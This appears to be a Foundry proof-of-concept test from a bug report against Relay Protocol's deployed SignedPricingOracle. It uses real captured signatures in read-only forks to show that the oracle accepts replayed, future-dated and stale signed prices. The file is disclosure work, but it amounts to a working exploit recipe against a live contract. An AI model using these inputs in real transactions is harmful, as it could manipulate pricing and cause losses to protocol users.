// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {Test, console} from "forge-std/Test.sol";

/// @title PoC — SignedPricingOracle accepts future-dated, stale and replayable signed prices
/// @notice Relay Protocol bug #4 (S3). All prices/signatures below are REAL,
///         captured from production trigger() calldata on Relay Chain
///         (chainId 537713). No solver key is needed: signatures are public
///         in trigger calldata, which is exactly the point of the bug.
/// @dev Read-only against the chain: every test forks Relay Chain at a
///      historical block (vm.createSelectFork) and performs local calls only.
///      No transaction is ever sent. The test is fully self-contained:
///      no fixture files are read at runtime (values were generated from
///      fixtures.json, see README.md).
struct Currency {
    string chainId;
    bytes currency;
}

struct Price {
    uint256 usdPrice;
    uint8 usdPriceDecimals;
    uint8 currencyDecimals;
    uint256 publishTime;
    uint256 expiration;
}

struct SignedPrice {
    string chainId;
    bytes currency;
    uint256 usdPrice;
    uint8 usdPriceDecimals;
    uint8 currencyDecimals;
    uint256 publishTime;
    uint256 expiration;
    bytes signature;
}

interface ISignedPricingOracle {
    function resolveUsdPrices(
        Currency[] calldata currencies,
        bytes calldata extraData
    ) external returns (Price[] memory prices);
    function SOLVER() external view returns (address);
}

contract SignedPricingOraclePoC is Test {
    ISignedPricingOracle constant ORACLE =
        ISignedPricingOracle(0xB1a79a089ad4a43EcD57DB9DCC95668c2b794dbC);
    address constant EXPECTED_SOLVER =
        0xf70da97812CB96acDF810712Aa562db8dfA3dbEF;
    string constant RPC_URL = "https://rpc.chain.relay.link";

    error PriceExpired(uint256 index, uint256 expiration);

    // --- Captured signed prices (real, from production trigger calldata) ---

    /// @dev From tx 0x75d61174... (block 5918170). Also used again on-chain
    ///      in tx 0x2b024ecb... (block 5918530): the replay this PoC replays.
    function _replayPrice() internal pure returns (SignedPrice memory sp) {
        sp.chainId = "base";
        sp.currency = hex"57c3e3c2d7b40b60abbe6f4fbaa19b37dbf3ac98";
        sp.usdPrice = 1;
        sp.usdPriceDecimals = 6;
        sp.currencyDecimals = 9;
        sp.publishTime = 1792709414;
        sp.expiration = 1792711214;
        sp.signature = hex"ae32925635308276238c2df436c529f3430fe567e0524783e5e8e7746a6e95424a925a39a8b64b5bc46c7106efed01bfc76e6188db825ab3ad3dec26fa270e301b";
    }

    /// @dev From tx 0x3aaa2911... (block 6575399), publishTime 1794583213.
    function _extremePrice0() internal pure returns (SignedPrice memory sp) {
        sp.chainId = "bnb";
        sp.currency = hex"8ac76a51cc950d9822d68b83fe1ad97b32cd580d";
        sp.usdPrice = 999732;
        sp.usdPriceDecimals = 6;
        sp.currencyDecimals = 18;
        sp.publishTime = 1794583213;
        sp.expiration = 1794585013;
        sp.signature = hex"d3c2bd537f01f969911e0ab35dedf830c1156af3f71dcaa421f6b0b8f06dd00e085e91e9b1d238502943ff381e3e6d9b228ce4e68e54acdc4054384d56cf10ab1b";
    }

    /// @dev From tx 0x3aaa2911... (block 6575399), publishTime 1794583213.
    function _extremePrice1() internal pure returns (SignedPrice memory sp) {
        sp.chainId = "base";
        sp.currency = hex"833589fcd6edb6e08f4c7c32d4f71b54bda02913";
        sp.usdPrice = 999750;
        sp.usdPriceDecimals = 6;
        sp.currencyDecimals = 6;
        sp.publishTime = 1794583213;
        sp.expiration = 1794585013;
        sp.signature = hex"62d1b1897ed187219e7f505bb72867f403ffb317fa049b8d4c3197981696bf780658af7c51d242e8f0c1d30b0cedbba8cd1095bb3998bff5a108b5dc8af236b81c";
    }

    /// @dev From tx 0x105b1991... (block 5426778), publishTime 1791298922.
    function _stalePrice() internal pure returns (SignedPrice memory sp) {
        sp.chainId = "bnb";
        sp.currency = hex"55d398326f99059ff775485246999027b3197955";
        sp.usdPrice = 999831;
        sp.usdPriceDecimals = 6;
        sp.currencyDecimals = 18;
        sp.publishTime = 1791298922;
        sp.expiration = 1791300722;
        sp.signature = hex"dba0dfb347a936e749e4e411adb155ebf235a7ccaad5d9fe3a922da89d7260f83a7d62189f6404e838c5b63bdb992c43e9298862a795f9b7f7044f00271bde231c";
    }

    function _call(
        SignedPrice memory sp
    ) internal returns (Price[] memory) {
        Currency[] memory curs = new Currency[](1);
        curs[0] = Currency(sp.chainId, sp.currency);
        SignedPrice[] memory sps = new SignedPrice[](1);
        sps[0] = sp;
        return ORACLE.resolveUsdPrices(curs, abi.encode(sps));
    }

    function testSanity_ForkedContractIsProdOracle() public {
        vm.createSelectFork(RPC_URL, 5918300);
        assertEq(ORACLE.SOLVER(), EXPECTED_SOLVER);
        console.log("SOLVER() =", ORACLE.SOLVER());
    }

    /// @notice REPLAY: this exact signed price was already consumed on-chain
    ///         in tx 0x75d61174... at block 5918170. We call the oracle again
    ///         at block 5918300 (360 blocks later) with the identical
    ///         price+signature, as a different order would. It is accepted.
    function testReplay_AlreadyConsumedSignedPriceAcceptedAgain() public {
        vm.createSelectFork(RPC_URL, 5918300);
        assertEq(block.timestamp, 1792709777);

        Price[] memory prices = _call(_replayPrice());

        assertEq(prices.length, 1);
        assertEq(prices[0].usdPrice, 1);
        assertEq(prices[0].usdPriceDecimals, 6);
        assertEq(prices[0].currencyDecimals, 9);
        assertEq(prices[0].publishTime, 1792709414);
        assertEq(prices[0].expiration, 1792711214);
        console.log(
            "REPLAY ACCEPTED: usdPrice=%s publishTime=%s expiration=%s",
            prices[0].usdPrice,
            prices[0].publishTime,
            prices[0].expiration
        );
    }

    /// @notice FUTURE-DATED: same price as above, but forked at block 5918169,
    ///         one block BEFORE its first on-chain use. publishTime (1792709414)
    ///         is 10s in the future vs block.timestamp (1792709404) — and the
    ///         oracle still returns it. RelayPriceOracle caps future prices
    ///         at +12s for this provider and +60s absolute; the signed path
    ///         has no such check at all.
    function testFutureDated_PublishTimeInFutureAccepted() public {
        vm.createSelectFork(RPC_URL, 5918169);
        assertEq(block.timestamp, 1792709404);

        SignedPrice memory sp = _replayPrice();
        assertGt(sp.publishTime, block.timestamp); // 10s in the future

        Price[] memory prices = _call(sp);
        assertEq(prices[0].usdPrice, 1);
        assertEq(prices[0].usdPriceDecimals, 6);
        console.log(
            "FUTURE-DATED ACCEPTED: publishTime=%s > block.timestamp=%s",
            prices[0].publishTime,
            block.timestamp
        );
    }

    /// @notice FUTURE-DATED (extreme): the two signed prices from tx
    ///         0x3aaa2911... (block 6575399) have publishTime 1794583213,
    ///         which is 73s in the future at fork block 6575398
    ///         (70s at execution). Both are accepted.
    function testFutureDatedExtreme_Minus70sAccepted() public {
        vm.createSelectFork(RPC_URL, 6575398);
        assertEq(block.timestamp, 1794583140);

        SignedPrice memory sp0 = _extremePrice0();
        SignedPrice memory sp1 = _extremePrice1();
        assertGt(sp0.publishTime, block.timestamp);
        assertGt(sp1.publishTime, block.timestamp);

        Currency[] memory curs = new Currency[](2);
        curs[0] = Currency(sp0.chainId, sp0.currency);
        curs[1] = Currency(sp1.chainId, sp1.currency);
        SignedPrice[] memory sps = new SignedPrice[](2);
        sps[0] = sp0;
        sps[1] = sp1;

        Price[] memory prices = ORACLE.resolveUsdPrices(
            curs,
            abi.encode(sps)
        );
        assertEq(prices[0].usdPrice, 999732);
        assertEq(prices[0].usdPriceDecimals, 6);
        assertEq(prices[1].usdPrice, 999750);
        assertEq(prices[1].usdPriceDecimals, 6);
        console.log(
            "FUTURE-DATED x2 ACCEPTED: usdPrice0=%s usdPrice1=%s",
            prices[0].usdPrice,
            prices[1].usdPrice
        );
        console.log(
            "publishTime=%s > block.timestamp=%s",
            prices[0].publishTime,
            block.timestamp
        );
    }

    /// @notice STALE: signed price from tx 0x105b1991... (block 5426778),
    ///         publishTime 1791298922. At fork block 5426777 it is already
    ///         1,066s old — far past the 300s maximum age of ANY on-chain
    ///         price route — yet it is accepted (expiry is 1791300722).
    function testStale_1066sOldPriceAccepted() public {
        vm.createSelectFork(RPC_URL, 5426777);
        assertEq(block.timestamp, 1791299988);

        SignedPrice memory sp = _stalePrice();
        uint256 age = block.timestamp - sp.publishTime;
        assertGt(age, 300); // older than any on-chain route allows
        console.log("price age at call: %s seconds", age);

        Price[] memory prices = _call(sp);
        assertEq(prices[0].usdPrice, 999831);
        assertEq(prices[0].usdPriceDecimals, 6);
        assertEq(prices[0].publishTime, 1791298922);
        console.log(
            "STALE ACCEPTED: usdPrice=%s age=%s seconds",
            prices[0].usdPrice,
            age
        );
    }

    /// @notice CONTROL: the ONLY time check in the contract is `expiration`.
    ///         Same call as the replay test, but forked at block 5919000,
    ///         whose timestamp (1792711766) is past expiration (1792711214).
    ///         It must revert with PriceExpired — proving that publishTime
    ///         freshness and replay are never checked, only expiry.
    function testControl_ExpiredPriceReverts() public {
        vm.createSelectFork(RPC_URL, 5919000);
        assertEq(block.timestamp, 1792711766);
        assertGt(block.timestamp, 1792711214); // past expiration

        vm.expectRevert(
            abi.encodeWithSelector(PriceExpired.selector, 0, 1792711214)
        );
        _call(_replayPrice());
        console.log("CONTROL PASSED: expired price reverts PriceExpired");
    }
}
